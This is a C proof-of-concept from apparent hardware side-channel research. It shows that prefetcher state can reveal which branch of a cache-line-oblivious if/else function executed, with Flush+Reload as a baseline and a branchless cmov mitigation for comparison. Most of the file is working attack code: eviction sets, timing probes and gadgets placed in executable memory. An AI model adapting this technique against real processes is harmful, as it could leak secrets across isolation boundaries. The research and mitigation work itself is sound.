/*
 * Experiment 8: Compiled-C Cache-Line-Oblivious `if/else` Branch Primitive PoC
 *                & Branchless `cmov` Mitigation
 *
 * Demonstrates ZenFetch's core architectural advantage over conventional cache
 * side channels on a REAL compiler-emitted C `if/else` function in `.text`
 * (no manually memcpy'd victim gadget):
 *
 *   1. `cacheline_oblivious_if_else(selector, line)`:
 *      - Both `if (selector)` and `else` load from the EXACT SAME 64-byte cache
 *        line (`line[0]` at +0 vs `line[1]` at +8).
 *      - A cache-line observer (Flush+Reload baseline) sees an L1D hit in BOTH
 *        branches -> 50% accuracy (indistinguishable).
 *      - Blind unprivileged PageSweep scans a 4 KB probe page (zero pagemap,
 *        zero sudo) to locate the unique byte offset whose 12-bit IPA hash
 *        collides with the compiled `if (selector)` load instruction in `.text`.
 *      - Invalidate+Probe then recovers a 64-bit pseudo-random branch sequence
 *        at ~98-100% accuracy purely from PA-indexed prefetcher state.
 *
 *   2. `branchless_cmov_load(selector, line)`:
 *      - Replaces the conditional load with `cmov` + one unified load instruction
 *        at a single IPA. Both `selector=0` and `selector=1` execute the exact
 *        same load IPA -> Invalidate+Probe accuracy collapses to 50.0% (random).
 */

#include "../include/zenfetch.h"
#include <getopt.h>
#include <time.h>

static double now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec * 1e3 + (double)ts.tv_nsec * 1e-6;
}

/* Real compiled C function in .text hardened against BOTH cache-line side channels
 * (both branches load the EXACT SAME 64-byte cache line: offset +0 vs +8) AND
 * speculative branch execution (LFENCE in each branch).
 * Because the two loads reside at distinct IPAs in .text, an IPA-indexed prefetcher
 * still distinguishes which branch executed! */
__attribute__((noinline, noclone, aligned(64)))
static uint64_t cacheline_oblivious_if_else(int selector, const volatile uint64_t *line) {
    uint64_t v;
    if (selector) {
        zf_lfence();
        asm volatile("movq 0(%1), %0\n" : "=r"(v) : "r"(line) : "memory");
    } else {
        zf_lfence();
        asm volatile("movq 8(%1), %0\n" : "=r"(v) : "r"(line) : "memory");
    }
    return v;
}

/* Mitigation: Branchless cmov + single unified load instruction. */
__attribute__((noinline, noclone))
static uint64_t branchless_cmov_load(int selector, const volatile uint64_t *line) {
    const volatile uint64_t *p0 = &line[1];
    const volatile uint64_t *p1 = &line[0];
    const volatile uint64_t *chosen = p0;
    asm volatile(
        "test %1, %1\n\t"
        "cmovnz %2, %0\n\t"
        : "+r"(chosen)
        : "r"(selector), "r"(p1)
        : "cc"
    );
    uint64_t v;
    asm volatile("movq (%1), %0\n" : "=r"(v) : "r"(chosen) : "memory");
    return v;
}

static void warm_and_flush_slice(uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        (void)*(volatile uint8_t *)(p + (size_t)i * ZF_PAGE_SIZE + 2048);
        zf_clflush(p + (size_t)i * ZF_PAGE_SIZE);
    }
    zf_barrier();
    zf_delay_cycles(4000);
}

static void fill_half_and_evictors(uint8_t *page, int half, int phase, size_t *out_ev_base) {
    memset(page, 0x90, ZF_PAGE_SIZE);
    size_t start = (half == 0) ? 0 : 0x800;
    size_t end   = (half == 0) ? 0x800 : (ZF_PAGE_SIZE - 3);
    size_t ev_base = (half == 0) ? 0xa00 : 0x200;

    for (size_t off = start + (size_t)phase; off < end; off += 4) {
        if (off + 4 <= ZF_PAGE_SIZE) {
            memcpy(page + off, ZF_LOAD_RET_GADGET, 4);
        }
    }
    for (int j = 0; j < 8; j++) {
        size_t low5 = (size_t)(phase + j * 4);
        for (int w = 0; w < 4; w++) {
            size_t eoff = ev_base + (size_t)w * 0x40 + low5;
            memcpy(page + eoff, ZF_LOAD_RET_GADGET, 4);
        }
    }
    __builtin___clear_cache((char *)page, (char *)(page + ZF_PAGE_SIZE));
    zf_cpuid_serialize();
    *out_ev_base = ev_base;
}

typedef uint64_t (*target_fn_t)(int, const volatile uint64_t *);

static uint64_t inv_probe_once(zf_load_fn_t a_load, zf_load_fn_t ev_fns[4],
                               uint8_t *ev_data, uint8_t *buf, size_t *cursor,
                               target_fn_t target_fn, int selector,
                               volatile uint64_t *target_line) {
    const int stride = 3;
    size_t sidx = ((*cursor)++) & 1U;
    uint8_t *p = buf + sidx * 16 * ZF_PAGE_SIZE;

    warm_and_flush_slice(p);
    for (int k = 0; k < 4; k++) {
        zf_clflush(ev_data + (size_t)k * 2 * ZF_PAGE_SIZE);
    }
    zf_clflush((const void *)target_line);
    zf_barrier();
    zf_delay_cycles(4000);

    /* Cleanly reset target set via 4 same-page same-set evictors */
    for (int k = 0; k < 4; k++) {
        ev_fns[k](ev_data + (size_t)k * 2 * ZF_PAGE_SIZE);
        zf_mfence();
    }
    zf_barrier();
    zf_delay_cycles(1500);

    /* Stage 1 (Prime): 3 strided misses (pages 0, 3, 6) */
    for (volatile int i = 0; i < 3; i++) {
        zf_call_gadget_nospec(a_load, p + (size_t)(i * stride) * ZF_PAGE_SIZE);
        zf_mfence();
    }
    zf_barrier();

    /* Stage 2 (Target execution): invokes real compiled C function */
    volatile uint64_t sink = target_fn(selector, target_line);
    (void)sink;
    zf_barrier();

    /* Stage 3 (Probe): 4th strided load (page 9) and time page 12 */
    zf_call_gadget_nospec(a_load, p + (size_t)(3 * stride) * ZF_PAGE_SIZE);
    zf_barrier();
    zf_delay_cycles(8000);

    return zf_time_load(p + (size_t)(4 * stride) * ZF_PAGE_SIZE);
}

/*
 * Blind PageSweep against the compiled `if (selector)` branch in `.text`:
 * Finds the unique offset on `probe_code` that is invalidated when selector==1
 * (misses >= threshold) while surviving when selector==0 (hits < threshold).
 */
static int blind_pagesweep_branch(uint8_t *probe_code, uint8_t *ev_data,
                                  uint8_t *buf, size_t *cursor,
                                  target_fn_t target_fn, volatile uint64_t *target_line,
                                  uint64_t threshold, int *out_tested) {
    int tested = 0;
    for (int half = 0; half < 2; half++) {
        size_t start = (half == 0) ? 0 : 0x800;
        size_t end   = (half == 0) ? 0x800 : (ZF_PAGE_SIZE - 3);
        for (int phase = 0; phase < 4; phase++) {
            size_t ev_base = 0;
            fill_half_and_evictors(probe_code, half, phase, &ev_base);

            for (size_t off = start + (size_t)phase; off < end; off += 4) {
                tested++;
                zf_load_fn_t cand = (zf_load_fn_t)(probe_code + off);
                size_t low5 = off & 0x1fU;
                zf_load_fn_t ev_fns[4];
                for (int w = 0; w < 4; w++) {
                    ev_fns[w] = (zf_load_fn_t)(probe_code + ev_base + (size_t)w * 0x40 + low5);
                }

                /* Fast screen: selector=1 must cause C2 invalidation (miss) twice */
                int misses = 0;
                for (int r = 0; r < 2; r++) {
                    if (inv_probe_once(cand, ev_fns, ev_data, buf, cursor,
                                       target_fn, 1, target_line) >= threshold) {
                        misses++;
                    }
                }
                if (misses == 2) {
                    /* Confirm differential: selector=0 hits, selector=1 misses */
                    int s0_hits = 0, s1_misses = 0;
                    for (int r = 0; r < 8; r++) {
                        if (inv_probe_once(cand, ev_fns, ev_data, buf, cursor,
                                           target_fn, 0, target_line) < threshold) s0_hits++;
                        if (inv_probe_once(cand, ev_fns, ev_data, buf, cursor,
                                           target_fn, 1, target_line) >= threshold) s1_misses++;
                    }
                    if (s0_hits >= 7 && s1_misses >= 7) {
                        if (out_tested) *out_tested = tested;
                        return (int)off;
                    }
                }
            }
        }
    }
    if (out_tested) *out_tested = tested;
    return -1;
}

/* Also locate any offset invalidated by selector=1 for the cmov function (to confirm
 * that even on the exact colliding IPA of branchless_cmov_load, BOTH selector=0 and
 * selector=1 invalidate identically -> zero distinguishability!). */
static int blind_pagesweep_any_inv(uint8_t *probe_code, uint8_t *ev_data,
                                   uint8_t *buf, size_t *cursor,
                                   target_fn_t target_fn, volatile uint64_t *target_line,
                                   uint64_t threshold) {
    for (int half = 0; half < 2; half++) {
        size_t start = (half == 0) ? 0 : 0x800;
        size_t end   = (half == 0) ? 0x800 : (ZF_PAGE_SIZE - 3);
        for (int phase = 0; phase < 4; phase++) {
            size_t ev_base = 0;
            fill_half_and_evictors(probe_code, half, phase, &ev_base);
            for (size_t off = start + (size_t)phase; off < end; off += 4) {
                zf_load_fn_t cand = (zf_load_fn_t)(probe_code + off);
                size_t low5 = off & 0x1fU;
                zf_load_fn_t ev_fns[4];
                for (int w = 0; w < 4; w++) {
                    ev_fns[w] = (zf_load_fn_t)(probe_code + ev_base + (size_t)w * 0x40 + low5);
                }
                int misses = 0;
                for (int r = 0; r < 3; r++) {
                    if (inv_probe_once(cand, ev_fns, ev_data, buf, cursor,
                                       target_fn, 1, target_line) >= threshold) misses++;
                }
                if (misses == 3) {
                    int m2 = 0;
                    for (int r = 0; r < 8; r++) {
                        if (inv_probe_once(cand, ev_fns, ev_data, buf, cursor,
                                           target_fn, 1, target_line) >= threshold) m2++;
                    }
                    if (m2 >= 7) return (int)off;
                }
            }
        }
    }
    return -1;
}

static void eval_sequence(const char *label, zf_load_fn_t a_load, zf_load_fn_t ev_fns[4],
                          uint8_t *ev_data, uint8_t *buf, size_t *cursor,
                          target_fn_t target_fn, volatile uint64_t *target_line,
                          uint64_t threshold, int n_bits, FILE *csv_fp) {
    uint64_t *l0 = (uint64_t *)malloc((size_t)n_bits * sizeof(uint64_t));
    uint64_t *l1 = (uint64_t *)malloc((size_t)n_bits * sizeof(uint64_t));
    int n0 = 0, n1 = 0, correct = 0, s0_hits = 0, s1_hits = 0;
    uint32_t rng = 0x2468ace1U;

    for (int i = 0; i < n_bits; i++) {
        int bit;
        if (n0 >= n_bits / 2) bit = 1;
        else if (n1 >= n_bits / 2) bit = 0;
        else {
            rng = rng * 1664525U + 1013904223U;
            bit = (int)((rng >> 24) & 1U);
        }

        uint64_t dt = inv_probe_once(a_load, ev_fns, ev_data, buf, cursor,
                                     target_fn, bit, target_line);
        int dec = (dt >= threshold) ? 1 : 0;
        if (dec == bit) correct++;
        if (bit == 0) {
            l0[n0++] = dt;
            if (dt < threshold) s0_hits++;
        } else {
            l1[n1++] = dt;
            if (dt < threshold) s1_hits++;
        }
        if (csv_fp) fprintf(csv_fp, "%s,%d,%d,%lu,%d\n", label, i, bit, (unsigned long)dt, dec);
    }

    qsort(l0, (size_t)n0, sizeof(uint64_t), zf_cmp_u64);
    qsort(l1, (size_t)n1, sizeof(uint64_t), zf_cmp_u64);
    printf("IF_PROBE,mode=%s,bits=%d,correct=%d,accuracy=%.2f,"
           "sel0_med=%lu,sel0_hits=%d/%d,sel1_med=%lu,sel1_hits=%d/%d\n",
           label, n_bits, correct, 100.0 * correct / n_bits,
           (unsigned long)l0[n0 / 2], s0_hits, n0,
           (unsigned long)l1[n1 / 2], s1_hits, n1);
    fflush(stdout);
    free(l0);
    free(l1);
}

int main(int argc, char **argv) {
    int core = 8;
    int n_bits = 64;
    const char *csv_path = NULL;
    int opt;

    while ((opt = getopt(argc, argv, "c:n:f:h")) != -1) {
        switch (opt) {
        case 'c': core = atoi(optarg); break;
        case 'n': n_bits = atoi(optarg); break;
        case 'f': csv_path = optarg; break;
        default:
            fprintf(stderr, "Usage: %s -c <core> [-n bits] [-f out.csv]\n", argv[0]);
            return 0;
        }
    }

    if (zf_pin_core(core) != 0) return 1;

    uint8_t *probe_code = (uint8_t *)mmap(NULL, ZF_PAGE_SIZE,
                                          PROT_READ | PROT_WRITE | PROT_EXEC,
                                          MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *buf = (uint8_t *)mmap(NULL, 32 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *ev_data = (uint8_t *)mmap(NULL, 16 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    uint8_t *target_page = (uint8_t *)mmap(NULL, 2 * ZF_PAGE_SIZE, PROT_READ | PROT_WRITE,
                                           MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    if (probe_code == MAP_FAILED || buf == MAP_FAILED ||
        ev_data == MAP_FAILED || target_page == MAP_FAILED) {
        perror("mmap");
        return 1;
    }
    memset(probe_code, 0x90, ZF_PAGE_SIZE);
    memset(buf, 0x42, 32 * ZF_PAGE_SIZE);
    memset(ev_data, 0x5a, 16 * ZF_PAGE_SIZE);
    memset(target_page, 0x11, 2 * ZF_PAGE_SIZE);

    for (int k = 0; k < 4; k++) {
        (void)*(volatile uint8_t *)(ev_data + (size_t)k * 2 * ZF_PAGE_SIZE + 2048);
    }
    volatile uint64_t *target_line = (volatile uint64_t *)(target_page + 0x200);
    target_line[0] = 0x1111222233334444ULL;
    target_line[1] = 0x5555666677778888ULL;
    (void)*(volatile uint8_t *)(target_page + 2048);

    zf_cal_t cal = zf_calibrate_threshold(buf);
    printf("CALIBRATION,core=%d,l1_hit=%lu,dram_miss=%lu,threshold=%lu\n",
           core, (unsigned long)cal.l1_hit_med,
           (unsigned long)cal.dram_miss_med, (unsigned long)cal.threshold);

    /* 1. Baseline: Traditional Flush+Reload on target_line cannot distinguish
     *    selector=0 vs selector=1 because BOTH branches load the SAME 64B cache line! */
    int fr_correct = 0, fr_s0_hits = 0, fr_s1_hits = 0;
    for (int i = 0; i < n_bits; i++) {
        int bit = i & 1;
        zf_clflush((const void *)target_line);
        zf_barrier();
        zf_delay_cycles(4000);
        volatile uint64_t sink = cacheline_oblivious_if_else(bit, target_line);
        (void)sink;
        zf_barrier();
        uint64_t dt = zf_time_load((const void *)target_line);
        int hit = (dt < cal.threshold) ? 1 : 0;
        if (bit == 0) fr_s0_hits += hit; else fr_s1_hits += hit;
        if (hit == bit) fr_correct++;
    }
    printf("FLUSH_RELOAD_BASELINE,bits=%d,sel0_hits=%d/%d,sel1_hits=%d/%d,accuracy=%.2f\n",
           n_bits, fr_s0_hits, n_bits / 2, fr_s1_hits, n_bits / 2,
           100.0 * fr_correct / n_bits);

    /* 2. Blind PageSweep against compiled `if (selector)` branch in .text
     *    Retry with fresh physical probe pages if the random frame lands on the
     *    3/4096 page-end edge (0xffd..0xfff). */
    size_t cursor = 0;
    double t0 = now_ms();
    int tested = 0;
    int off_if = -1;
    uint8_t *stale_pages[4] = {0};
    int n_stale = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        off_if = blind_pagesweep_branch(probe_code, ev_data, buf, &cursor,
                                        cacheline_oblivious_if_else, target_line,
                                        cal.threshold, &tested);
        if (off_if >= 0) break;
        if (attempt < 3) {
            uint8_t *next_page = (uint8_t *)mmap(NULL, ZF_PAGE_SIZE,
                                                 PROT_READ | PROT_WRITE | PROT_EXEC,
                                                 MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
            if (next_page == MAP_FAILED) break;
            memset(next_page, 0x90, ZF_PAGE_SIZE);
            stale_pages[n_stale++] = probe_code;
            probe_code = next_page;
        }
    }
    for (int i = 0; i < n_stale; i++) munmap(stale_pages[i], ZF_PAGE_SIZE);
    n_stale = 0;
    double sweep_ms = now_ms() - t0;
    if (off_if < 0) {
        fprintf(stderr, "ERROR: Blind PageSweep failed against compiled if/else branch.\n");
        munmap(target_page, 2 * ZF_PAGE_SIZE);
        munmap(ev_data, 16 * ZF_PAGE_SIZE);
        munmap(buf, 32 * ZF_PAGE_SIZE);
        munmap(probe_code, ZF_PAGE_SIZE);
        return 1;
    }
    printf("BRANCH_PAGESWEEP,found_off=0x%03x,offsets_tested=%d,elapsed_ms=%.2f\n",
           (unsigned)off_if, tested, sweep_ms);

    FILE *fp = csv_path ? fopen(csv_path, "w") : NULL;
    if (fp) fprintf(fp, "mode,bit_idx,selector,probe_cycles,decoded\n");

    memset(probe_code, 0x90, ZF_PAGE_SIZE);
    zf_load_fn_t a_if = zf_place_gadget(probe_code, (size_t)off_if);
    zf_load_fn_t ev_if[4];
    size_t ev_base = (off_if < 0x800) ? 0xa00 : 0x200;
    for (int w = 0; w < 4; w++) {
        ev_if[w] = zf_place_gadget(probe_code, ev_base + (size_t)w * 0x40 + ((size_t)off_if & 0x1fU));
    }
    eval_sequence("if_else_branch", a_if, ev_if, ev_data, buf, &cursor,
                  cacheline_oblivious_if_else, target_line, cal.threshold, n_bits, fp);

    /* 3. Mitigation: Branchless `cmov` + single unified load IPA
     *    Retry with fresh physical probe pages on the rare 3/4096 page-end edge so
     *    we always probe the genuine colliding IPA of `branchless_cmov_load`. */
    int off_cmov = -1;
    for (int attempt = 0; attempt < 4; attempt++) {
        off_cmov = blind_pagesweep_any_inv(probe_code, ev_data, buf, &cursor,
                                           branchless_cmov_load, target_line, cal.threshold);
        if (off_cmov >= 0) break;
        if (attempt < 3) {
            uint8_t *next_page = (uint8_t *)mmap(NULL, ZF_PAGE_SIZE,
                                                 PROT_READ | PROT_WRITE | PROT_EXEC,
                                                 MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
            if (next_page == MAP_FAILED) break;
            memset(next_page, 0x90, ZF_PAGE_SIZE);
            stale_pages[n_stale++] = probe_code;
            probe_code = next_page;
        }
    }
    for (int i = 0; i < n_stale; i++) munmap(stale_pages[i], ZF_PAGE_SIZE);
    if (off_cmov < 0) {
        fprintf(stderr, "ERROR: Blind PageSweep failed against branchless_cmov_load.\n");
        if (fp) fclose(fp);
        munmap(target_page, 2 * ZF_PAGE_SIZE);
        munmap(ev_data, 16 * ZF_PAGE_SIZE);
        munmap(buf, 32 * ZF_PAGE_SIZE);
        munmap(probe_code, ZF_PAGE_SIZE);
        return 1;
    }
    memset(probe_code, 0x90, ZF_PAGE_SIZE);
    zf_load_fn_t a_cmov = zf_place_gadget(probe_code, (size_t)off_cmov);
    zf_load_fn_t ev_cmov[4];
    size_t ev_base2 = (off_cmov < 0x800) ? 0xa00 : 0x200;
    for (int w = 0; w < 4; w++) {
        ev_cmov[w] = zf_place_gadget(probe_code, ev_base2 + (size_t)w * 0x40 + ((size_t)off_cmov & 0x1fU));
    }
    eval_sequence("branchless_cmov", a_cmov, ev_cmov, ev_data, buf, &cursor,
                  branchless_cmov_load, target_line, cal.threshold, n_bits, fp);

    if (fp) fclose(fp);

    munmap(target_page, 2 * ZF_PAGE_SIZE);
    munmap(ev_data, 16 * ZF_PAGE_SIZE);
    munmap(buf, 32 * ZF_PAGE_SIZE);
    munmap(probe_code, ZF_PAGE_SIZE);
    return 0;
}
